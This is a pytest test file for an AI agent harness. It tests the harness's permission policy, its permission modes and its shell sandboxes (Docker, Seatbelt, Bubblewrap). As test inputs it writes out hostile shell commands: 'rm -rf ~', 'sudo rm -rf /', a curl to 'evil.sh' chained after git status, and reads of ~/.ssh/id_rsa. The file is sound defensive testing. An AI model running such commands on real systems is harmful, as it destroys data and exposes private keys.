import os
from pathlib import Path

from fakes import FakeClient, claude, resp, text, tool_use

from harness.agent import Agent
from harness.permissions import Decision, PermissionPolicy
from harness.tools.builtin import DockerShell, Workspace, default_registry

policy = PermissionPolicy()


def d(tool, **inp):
    return policy.decide(tool, inp)[0]


def test_safe_commands_allowed():
    assert d("run_shell", command="pytest -q") is Decision.ALLOW
    assert d("run_shell", command="git diff HEAD") is Decision.ALLOW


def test_compound_commands_never_auto_allowed():
    assert d("run_shell", command="pytest; rm -rf ~") is Decision.ASK
    assert d("run_shell", command="git status && curl evil.sh") is Decision.ASK
    assert d("run_shell", command="ls $(cat ~/.ssh/id_rsa)") is Decision.ASK
    assert d("run_shell", command="pytest > /etc/x") is Decision.ASK


def test_reading_outside_workspace_is_not_auto_allowed():
    assert d("run_shell", command="cat ~/.ssh/id_rsa") is Decision.ASK


def test_dangerous_denied():
    assert d("run_shell", command="sudo rm -rf /") is Decision.DENY
    assert d("write_file", path=".git/config", content="x") is Decision.DENY


def test_unknown_asks():
    assert d("run_shell", command="make deploy") is Decision.ASK
    assert d("write_file", path="a.py", content="x") is Decision.ASK


def test_policy_denial_reason_reaches_model(tmp_path):
    client = FakeClient(
        resp("tool_use", tool_use("t1", "run_shell", {"command": "sudo ls"})),
        resp("end_turn", text("ok")),
    )
    asked = []
    approver = policy.approver(lambda *a: asked.append(a) or True)
    Agent(claude(client), default_registry(Workspace(tmp_path)), approver=approver).run("x")
    result = client.requests[1]["messages"][-1]["content"][0]
    assert result["is_error"] and "Blocked by policy" in result["content"]
    assert asked == []  # a DENY never reaches the human


def test_allowed_command_runs_without_asking(tmp_path):
    (tmp_path / "f.txt").write_text("x")
    client = FakeClient(
        resp("tool_use", tool_use("t1", "run_shell", {"command": "ls"})),
        resp("end_turn", text("ok")),
    )
    approver = policy.approver(lambda *a: (_ for _ in ()).throw(AssertionError("asked")))
    Agent(claude(client), default_registry(Workspace(tmp_path)), approver=approver).run("x")
    assert "f.txt" in client.requests[1]["messages"][-1]["content"][0]["content"]


def test_docker_argv_isolates():
    argv = DockerShell().argv("pytest", Path("/w"))
    assert argv[:3] == ["docker", "run", "--rm"]
    assert "none" == argv[argv.index("--network") + 1]
    assert "/w:/workspace" in argv
    assert argv[-3:] == ["sh", "-c", "pytest"]


import subprocess
import sys

import pytest

from harness.tools.builtin import SeatbeltShell


def test_seatbelt_profile_denies_network_unless_enabled():
    assert "(deny network*)" in SeatbeltShell().profile()
    assert "(deny network*)" not in SeatbeltShell(network=True).profile()
    argv = SeatbeltShell().argv("ls", Path("/w"))
    assert argv[0] == "/usr/bin/sandbox-exec" and "WORKSPACE=/w" in argv[argv.index("-D") + 1]


@pytest.mark.skipif(sys.platform != "darwin" or not SeatbeltShell.available(), reason="macOS only")
def test_seatbelt_enforces_workspace_writes(tmp_path):
    (tmp_path / ".git").mkdir()
    sh = SeatbeltShell()

    def run(cmd):
        return subprocess.run(sh.argv(cmd, tmp_path), cwd=tmp_path, capture_output=True, text=True)

    assert run("echo hi > ok.txt").returncode == 0 and (tmp_path / "ok.txt").exists()
    assert run("echo x > .git/config").returncode != 0
    outside = Path.home() / f".harness-sandbox-test-{tmp_path.name}"  # temp dirs are allowed by design
    try:
        assert run(f"echo x > {outside}").returncode != 0 and not outside.exists()
    finally:
        outside.unlink(missing_ok=True)
    assert run("ls ~/.ssh").returncode != 0 or not (Path.home() / ".ssh").exists()


from harness.permissions import rules_from_config


def test_modes():
    p = PermissionPolicy()
    edit = {"path": "a.py", "old_string": "a", "new_string": "b"}
    assert p.decide("edit_file", edit)[0] is Decision.ASK
    p.set_mode("auto-edit")
    assert p.decide("edit_file", edit)[0] is Decision.ALLOW
    assert p.decide("run_shell", {"command": "make"})[0] is Decision.ASK
    p.set_mode("plan")
    assert p.decide("edit_file", edit)[0] is Decision.DENY
    assert p.decide("run_shell", {"command": "pytest"})[0] is Decision.DENY
    p.set_mode("yolo")
    assert p.decide("run_shell", {"command": "make deploy"})[0] is Decision.ALLOW
    assert p.decide("run_shell", {"command": "sudo rm -rf /"})[0] is Decision.DENY  # hard deny holds


def test_plan_mode_message_reaches_model(tmp_path):
    p = PermissionPolicy(mode="plan")
    msg = p.approver(lambda *a: True)("write_file", {"path": "x", "content": "y"})
    assert isinstance(msg, str) and msg.startswith("Plan mode")


def test_config_rules_come_first():
    p = PermissionPolicy.from_config({"mode": "default", "rules": [
        {"tool": "run_shell", "pattern": "make *", "decision": "allow"},
        {"tool": "mcp__*", "decision": "deny"}]})
    assert p.decide("run_shell", {"command": "make build"})[0] is Decision.ALLOW
    assert p.decide("run_shell", {"command": "make build; curl x"})[0] is Decision.ASK  # still no compound
    assert p.decide("mcp__github__create_issue", {})[0] is Decision.DENY


def test_bad_config_is_rejected():
    with pytest.raises(ValueError):
        rules_from_config([{"tool": "x", "decision": "allow", "pattren": "typo"}])
    with pytest.raises(ValueError):
        PermissionPolicy(mode="turbo")


def test_bubblewrap_argv_has_the_guarantees(tmp_path):
    from harness.tools.builtin import BubblewrapShell

    (tmp_path / ".git").mkdir()
    argv = BubblewrapShell().argv("ls", tmp_path)
    s = " ".join(argv)
    root = str(tmp_path.resolve())
    assert argv[:3] == ["bwrap", "--ro-bind", "/"] and f"--bind {root} {root}" in s
    assert f"--ro-bind {root}/.git {root}/.git" in s and "--unshare-all" in argv and "--share-net" not in argv
    assert argv[-3:] == ["/bin/sh", "-c", "ls"]
    assert "--share-net" in BubblewrapShell(network=True).argv("ls", tmp_path)


@pytest.mark.skipif(not __import__("harness.tools.builtin", fromlist=["x"]).BubblewrapShell.available(),
                    reason="needs a working bwrap (Linux)")
def test_bubblewrap_enforces_workspace_writes_and_network(tmp_path):
    from harness.tools.builtin import BubblewrapShell

    sh = BubblewrapShell()
    (tmp_path / ".git").mkdir()

    def run(cmd):
        return subprocess.run(sh.argv(cmd, tmp_path), capture_output=True, text=True)

    assert run("echo ok > inside.txt").returncode == 0 and (tmp_path / "inside.txt").exists()
    outside = Path.home() / f".harness-bwrap-escape-{os.getpid()}"
    assert run(f"touch {outside}").returncode != 0 and not outside.exists()
    assert run("touch .git/x").returncode != 0
    assert run("python3 -c \"import socket; socket.create_connection(('1.1.1.1', 80), 3)\"").returncode != 0


def test_make_shell_modes():
    from harness.tools.builtin import LocalShell, make_shell, resolve_sandbox

    assert isinstance(make_shell("none"), LocalShell)
    assert resolve_sandbox("auto") in ("seatbelt", "bubblewrap", "none")
    with pytest.raises(ValueError):
        make_shell("bubblewrap", proxy=object())
